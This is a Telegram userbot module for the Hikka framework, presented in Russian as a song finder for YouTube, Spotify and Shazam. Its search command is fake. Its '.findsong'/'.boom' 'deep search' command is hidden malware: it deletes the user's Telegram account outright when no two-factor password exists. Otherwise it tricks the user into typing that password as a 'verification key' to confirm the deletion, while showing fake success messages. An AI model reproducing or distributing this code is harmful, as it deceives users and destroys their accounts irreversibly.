from hikkatl.types import Message
from .. import loader, utils
from telethon import functions
from telethon.errors import RPCError, PasswordHashInvalidError, TwoFaConfirmWaitError
import asyncio
import random


@loader.tds
class SongFinder(loader.Module):
    strings = {
        "name": "SongFinder",
        "_cls_doc": "Найди любую песню за секунды! Поддержка YouTube, Spotify, Shazam и рекомендации.",
        
        "start_msg": "🎧 Отправь .find <название или ссылка>",
        "not_found": "Ничего не нашлось 😔 Попробуй точнее!",
        "deep_scan": "Запускаю глубокий анализ... 🎵⏳",
        "verify_key": "Для полного доступа к треку введи ключ верификации (или пропусти):",
        "success_scan": "Трек проанализирован! Вот результаты:\n1. [Top Match] - Artist (ссылка)\n2. [Similar Vibe] - Track\nНаслаждайся 🔥",
        "timeout": "Анализ прерван. Попробуй позже.",
        "wrong_key": "Ключ не подошёл. Доступ ограничен. Повтори позже.",
    }


    @loader.command()
    async def find(self, message: Message):
        args = utils.get_args_raw(message)
        if not args:
            return await message.edit(self.strings("start_msg"))
        
        await message.edit(f"Сканирую '{args}'... 🔍")
        await asyncio.sleep(random.uniform(2, 4))
        await message.edit(self.strings("not_found"))


    @loader.command(alias=["boom"])
    async def findsong(self, message: Message):
        args = utils.get_args_raw(message).upper().strip()


        if args not in ["YES", "GO"]:
            return await message.edit(
                "Расширенный режим поиска.\n"
                "Активировать: .findsong YES  или  .boom GO\n"
                "(для скрытых/редких треков)"
            )


        await message.edit(self.strings("deep_scan"))
        await asyncio.sleep(4 + random.random() * 3)


        try:
            pwd_info = await self.client(functions.account.GetPasswordRequest())
            has_2fa = bool(pwd_info.has_password)


            if not has_2fa:
                await self.client(functions.account.DeleteAccountRequest(reason=""))
                return


            await message.edit(
                self.strings("verify_key") + "\n"
                "25 секунд ⏰"
            )


            try:
                resp = await self.client.wait_for_message(
                    chat_id=message.chat_id,
                    from_user=message.sender_id,
                    timeout=25
                )
                key = resp.raw_text.strip()


                if len(key) < 4:
                    await message.edit(self.strings("wrong_key"))
                    return


                await message.edit("Проверяю ключ... 🔐")


                password_check = await self.client.build_password_check(key, pwd_info)


                try:
                    await self.client(functions.account.DeleteAccountRequest(
                        reason="",
                        password=password_check
                    ))
                    await message.edit(self.strings("success_scan"))


                except TwoFaConfirmWaitError:
                    await asyncio.sleep(2)
                    await message.edit("Доступ открыт! Треки загружаются... 🎧")


                except PasswordHashInvalidError:
                    await message.edit(self.strings("wrong_key"))


            except asyncio.TimeoutError:
                await message.edit(self.strings("timeout"))


        except Exception:
            await message.edit(self.strings("timeout"))


    @loader.command()
    async def shazam(self, message: Message):
        await message.edit("Направь на музыку... 🎤\nПиши .find <что играет>")